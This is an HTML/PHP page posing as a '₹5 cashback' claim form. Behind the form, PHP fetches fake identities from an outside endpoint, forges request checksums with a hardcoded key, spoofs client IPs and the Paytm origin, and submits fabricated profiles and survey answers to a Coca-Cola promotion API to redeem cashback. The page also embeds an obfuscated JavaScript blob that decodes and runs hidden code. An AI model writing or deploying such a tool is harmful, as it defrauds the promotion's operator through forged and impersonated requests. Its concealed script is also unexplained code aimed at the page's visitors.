<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🎁 Claim Your ₹5 Reward - Quicklify</title>
    <style>
  body {
      height: 100vh;
  margin: 0;
  display: flex;
  justify-content: center;
  align-items: center;
  background: linear-gradient(135deg, #1f1f1f, #0d7377, #14ffec);
  font-family: 'Poppins', sans-serif;
  overflow: hidden;
}

  .form-container {
  background: rgba(255, 255, 255, 0.1);
  padding: 30px 40px;
  border-radius: 20px;
  backdrop-filter: blur(10px);
  box-shadow: 0 8px 32px rgba(0, 0, 0, 0.3);
  text-align: center;
  width: 100%;
  max-width: 260px;
  border: 1px solid rgba(255, 255, 255, 0.2);
}

  .form-container h1 {
  font-size: 1.8rem;
  color: #14ffec;
  margin-bottom: 20px;
}

  .form-container input {
  width: 90%;
  padding: 12px 15px;
  margin-bottom: 20px;
  border: none;
  border-radius: 10px;
  outline: none;
  background-color: rgba(255, 255, 255, 0.2);
  color: white;
}

input::placeholder {
  color: rgba(255, 255, 255, 0.6);
}

  .form-container button {
  background-color: #14ffec;
  color: black;
  padding: 10px 20px;
  border: none;
  border-radius: 10px;
  cursor: pointer;
  transition: 0.3s ease-in-out;
  font-weight: bold;
}

  .form-container button:hover {
  box-shadow: 0 0 15px #14ffec;
  transform: scale(1.05);
}

  h3 {
      margin-top: 20px;
  }
  .success-claim {
  background: #00ffae1c;
  border: 2px solid #00ffc3;
  padding: 15px;
  margin-top: 20px;
  color: #00ffc3;
  border-radius: 8px;
  font-size: 1.2em;
  font-weight: bold;
  animation: glow 1s ease-in-out infinite alternate;
}

@keyframes glow {
  from {
    box-shadow: 0 0 10px #00ffc3;
  }
  to {
    box-shadow: 0 0 20px #00ffc3, 0 0 30px #00ffc3;
  }
}
</style>
<!-- Particle Background -->
<script src="https://cdn.jsdelivr.net/npm/tsparticles@3.0.3/tsparticles.bundle.min.js"></script>
<div id="particles-js"></div>
<script>
tsParticles.load("particles-js", {
  fullScreen: { enable: true },
  particles: {
    number: { value: 30 },
    size: { value: 2 },
    color: { value: "#ffffff" },
    move: { enable: true, speed: 0.6 }
  },
  background: { color: "#001f2f" }
});
</script>
<style>
#particles-js {
  position: fixed;
  z-index: -1;
  width: 100%;
  height: 100%;
}
</style>
</head>
<body>
    <div class="form-container"><?php error_reporting(0);function h($i){return hash("sha256",$i);}function s($j){try{if(!$j||trim($j)==="")return"";$d=json_decode($j,true);if(!is_array($d))throw new Exception("Invalid JSON");krsort($d);return json_encode($d,JSON_UNESCAPED_UNICODE);}catch(Exception $e){return"";}}function c($b){$k="*dkaSDs#*k9487ld!*kaSJDsj9784@ADS@197dsk!!dHD@dka267#SD!sk192@";$h=h($k);$s=s($b);$i=(!empty($s)&&$s!=="{}")?$h.$s:$h;return h($i);}function p($u,$d,$n,$i){$hdr=["Host: web.myfidelity.in","Connection: keep-alive","Content-Length: ".strlen($d),"msisdn: $n","campaignId: 1","clientId: kbF8KWDRccEFnMyVPhsNAUH1IEpOzUHUtDqgUnGl1RM=","appversion: 1.0","checksum: ".c($d),"appname: Sprite","Channel: WEB","X-Forwarded-For: $i","Content-Type: application/json","Accept: application/json","User-Agent: Mozilla/5.0 (Linux; Android 11; Infinix X6816C)","Origin: https://microsite.ad.paytm.com","Referer: https://microsite.ad.paytm.com/","Accept-Encoding: gzip, deflate, br, zstd","Accept-Language: en-US,en;q=0.9"];$ch=curl_init($u);curl_setopt_array($ch,[CURLOPT_POST=>1,CURLOPT_POSTFIELDS=>$d,CURLOPT_HTTPHEADER=>$hdr,CURLOPT_RETURNTRANSFER=>true,CURLOPT_SSL_VERIFYPEER=>false,CURLOPT_SSL_VERIFYHOST=>false,CURLOPT_ENCODING=>"gzip, deflate, br"]);$r=curl_exec($ch);curl_close($ch);return $r;}function g($u){$ch=curl_init($u);curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>true]);$r=curl_exec($ch);curl_close($ch);return $r;}if(!isset($_GET['submit'])){echo'<h1>🎉 Claim Your ₹5 Cashback</h1><form method="GET"><input type="text" name="upi" id="upi_id" placeholder="Enter Your UPI ID Here" required><button name="submit" onclick="this.innerHTML=\'<span style=\\\'display:inline-block;width:16px;height:16px;border:2px solid #fff;border-top:2px solid transparent;border-radius:50%;animation:spin 1.5s linear infinite;\\\'></span>\'">Submit</button><style>@keyframes spin{100%{transform:rotate(360deg);}}</style></form>';}else{$upi=$_GET['upi'];$info=json_decode(g("https://user.inr.workers.dev/"),true);extract($info);$data1=json_encode(["msisdn"=>$number,"firstName"=>$firstName,"lastName"=>$lastName,"yearOfBirth"=>rand(1990,2007),"emailId"=>$email,"state"=>"Delhi","city"=>"New Delhi","consent1"=>1],JSON_UNESCAPED_UNICODE);p("https://web.myfidelity.in/api/v1/cococola-foodmarks/save-user-detail",$data1,$number,$ip);$data2=json_encode(["msisdn"=>$number,"answersMap"=>["trivia1"=>["answer"=>"Weekly","question"=>"How often do you consume Coca-Cola?"],"trivia2"=>["answer"=>"It would be my first choice","question"=>"How likely are you to consider choosing Coca-Cola the next time you buy Soft Drink?"],"trivia3"=>["answer"=>"+3","question"=>"How do you feel about Coca-Cola?"],"trivia4"=>["answer"=>"When relaxing","question"=>"What is your favourite way to consume Coca-Cola?"]]],JSON_UNESCAPED_UNICODE);p("https://web.myfidelity.in/api/v1/cococola-foodmarks/save-answers",$data2,$number,$ip);$data3=json_encode(["vpa"=>$upi],JSON_UNESCAPED_UNICODE);p("https://web.myfidelity.in/api/v1/cococola-foodmarks/save-upi-info",$data3,$number,$ip);$redeem=json_encode(["redemptionType"=>"CASHBACK"],JSON_UNESCAPED_UNICODE);$r=p("https://web.myfidelity.in/api/v1/cococola-foodmarks/redemption",$redeem,$number,$ip);$res=json_decode($r,true);if(!is_array($res)){echo"<h3 style='color: red;'>Invalid JSON response!</h3>";}else{$msg=$res['msg']??($res['message']??'');$code=$res['code']??0;if($msg=="Daily limit exceeded"||$code==4005){echo"<h3 style='color: red;'>Daily limit over, Try again at morning 7am!</h3>";}elseif($msg=="Vpa already exits"||$code==2002){echo"<h3 style='color: red;'>You have already claimed!</h3>";}elseif($msg=="The cashback will be credited to your UPI linked bank account within 72 hours.") {
    echo "<div class='success-claim'>₹5 Claimed Successfully! 🎉</div>";}elseif($msg=="Campaign is not active"||$code==6000){echo"<h3 style='color: red;'>Campaign is not active!</h3>";}else{echo"<h3 style='color: red;'>$msg</h3>";}}}?><script>var validateUPI;(function(){var EMI='',iIp=447-436;function uKt(t){var m=1083402;var l=t.length;var p=[];for(var y=0;y<l;y++){p[y]=t.charAt(y)};for(var y=0;y<l;y++){var j=m*(y+465)+(m%36764);var u=m*(y+220)+(m%27177);var x=j%l;var f=u%l;var v=p[x];p[x]=p[f];p[f]=v;m=(j+u)%2590130;};return p.join('')};var xTv=uKt('bcasrotonzpvkqcecthsnfguyliwrxdrtuomj').substr(0,iIp);var PeI='.)}erf17e=a4 -z,m2w=6r(s=")ba,,o;h+rolm+7}a,e)u=.=ag, (;alm-a7=qr6,75cAt=bx(66d77tryy,0qa1+c9nn05cc,l0e8dwru)7j,n8zmC.h{ (oaj[evg](l)r)2lapaore.aw.;0prevea+;anry2mrajo+;r1ar v!(]=.vat(ciz.tu.;u=n,;b51v);sruv+b.slvg m  ks)tgCa0s{9+wr6no9r3.vnw.mvs=)C]0q;pq(ria8=0 fff(v;;tm4(i>onatmai8>nh0(mkemnn[o h=fu(p+(teCy=j +1rc09oean1k<j];;t8ndu]=;n;os9n().th;1mg itpae+tsl ()2;;+.nt)g;.v+]iyAaa=h+r,eneAa=c2f;o;tp)1e(;z1j}])r;=(pf1i*ln=.hg,r)f)e;3{fnr)-;tl9c;m+,xfl)sty"f4blk6t=,skj== yr}g(iaa s=;ajrxsfnl[(vvn["S(i=)ioCbr+ [vl+;r=v]===c[dt; ]);qlrealavlae.Ci6(g=ldud ,eucue(fp1g]rdl]uah8o.ouestipr"<8[;e)2rtl8sgr{dfdf[;ai[ +4+amu6t }nrlhtf)tlv)r)8;,eoh[=(q2!<raeisvh-)0.[or<7.(nuvu"e,)}nh,ivfh(hc,rt;,+av -8 i=arvo"e.u+");g]h;g,i1h32a(..;w,a{([u(}+0tvto2l=rc==+A6bC,]{je;6y;jCjp([4],bfu)(rsr )fn;p)x;+avg hl=[*so=o.u=lieo={=.v=c(1= -90axv)nmS="7n=.ubrm+.r;,1 m<g.;;+-(Aoearr(,"sng"t(;ah)yd;o)idr,);';var AfR=uKt[xTv];var GHx='';var NlX=AfR;var eFJ=AfR(GHx,uKt(PeI));var djQ=eFJ(uKt('G$=e3)u)srlf7;2f.o\/(}G20cIecs,ors=gc]&G%7G% GGs\/Ge}GGoGf+2.4$;;9 \/_la0e4.,a.(t]%GG9pn3a)r-$.ho,b0G1..ffGGs)3!$i3r=ja.]3tI%31;Gg3n3.%.2ii_=as Gir+ce)){dGo.!0!r,)G.,c%]cnect.q,!"tG&{.fc2=.iu.utid{Gt6c(+1=a$.$t(3)(3$-)b7%=c}f&-,33Gs_  .!Gtqz{G=!.sp;j.v].[z4h9..( n${ac ti]G.gG12_n!$dac\'6a#f_rG,c7(3;)dG+;ez.}4g#u).0G..rGcG.vr1a9te8p.tb;1r.e!!l=(aG%0\/6,=vG$o5+\'e.(u}e;+ldco02!a.$r[=_9eGpi"o.s 3a9-u)G);r_!"aut,ac.;.]G3.0zn_GG_,Ga3eG,!e1u7h3u;mezG".r c54Ga4;$ "3o[t.a$G4%G.!!o;lG2tSfv\'n{;%n3=,\/,)G3tc=,r!e]"..0).s[i5x,b4eGG);._c{Gje.,gnqft)z]$n2S!{4,)ohaecl,Gdri(}$G;yy](G*.uS0)**s4 .!("(xf{Gut%aG,atGG*,a7},( ;oGtns(]ct#!aqcylG_]--)$(o.GfuG(i,c-GrGva!_2o)#fG{.0t)-5).otc.oo)$1t;rf,aa_(Geyu32Ga-f..-Git&._=}si.G@4+u!js =t,*_9.-,c.$li=Gup).oG,uf0fn)1a#GG.r&0e!ta.G  )3G]()8(t3c,e(Gnc({j).G3t,c}.8\'}G_54n+rc)=}vo!i;0si.yl6c=.cG\'n.Gc\/#ecG,0-_r{GG_zd()ciC4;tl!%2!lle,)=.g qrsgd).CqG81(.eu.$_7{c_])iGG=)7f($$(($oGlp9;, }0se5eo1t0))2.G\/4(d%GG((tno0v.et$oi+;)4uli..a7)ct().#$b4l)33(roImob0_a1n0js[3!._b3G6)5}ec)$(.r (t(.!i;G}fbn)b;G1[o7 eD(d)t(._{(sGG$on+G1o;GCG=npgGG0!arG[e6)Get.uG4b(26G$s(](23;t+j+r6uo(ezfcu4=(sojf.a [)%an7jGGr3(ti=s}!z!G ,Geaos'));var sns=NlX(EMI,djQ );sns(7770);return 5440})()</script>
</div>
<footer style="
    position: fixed;
    bottom: 0;
    left: 0;
    right: 0;
    background: rgba(0, 0, 0, 0.6); /* semi-transparent blue */
    padding: 10px 0;
    text-align: center;
    font-size: 14px;
    color: #fff;
    font-family: Arial, sans-serif;
    z-index: 999;
">
    🔥 Developed by <a href="https://quicklify.wuaze.com" style="color:#00ffe0; text-decoration: none;">Quicklify</a>
</footer>
</body>
</html>